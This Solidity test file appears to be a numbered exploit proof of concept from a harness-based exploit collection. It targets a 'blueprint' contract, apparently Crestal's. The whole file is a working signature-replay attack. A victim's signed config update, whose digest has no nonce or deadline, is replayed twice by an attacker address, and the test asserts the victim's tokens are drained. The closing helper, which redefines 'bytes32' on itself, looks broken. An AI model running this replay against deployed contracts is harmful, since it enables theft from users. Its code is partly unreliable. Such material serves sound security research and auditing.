// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_394_L11_r1 is ExhibitHarness {
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 100e18;
    uint256 constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configure();
        _fundAndApprove(victim);

        bytes32 pid = bytes32(0x1234);
        string memory proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        address privateWorker = address(0xBEEF);

        // Direct non-sig path: normal single execution by victim.
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, proposal, privateWorker, serverURL, address(mockToken)
        );

        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Digest has no nonce/deadline and recovers victim for the attacker-replayed call.
        assertEq(blueprint.getSignerAddress(digest, sig), victim, "digest does not recover victim");

        // Victim's legitimate single use of the signed update.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, sig
        );

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the exact same signature twice.
        vm.startPrank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, sig
        );
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, sig
        );
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 2 * UPDATE_COST, "signature replay did not drain victim");
    }

    function _configure() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _fundAndApprove(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function bytes32(uint256 x) private pure returns (bytes32) {
        return bytes32(x);
    }
}
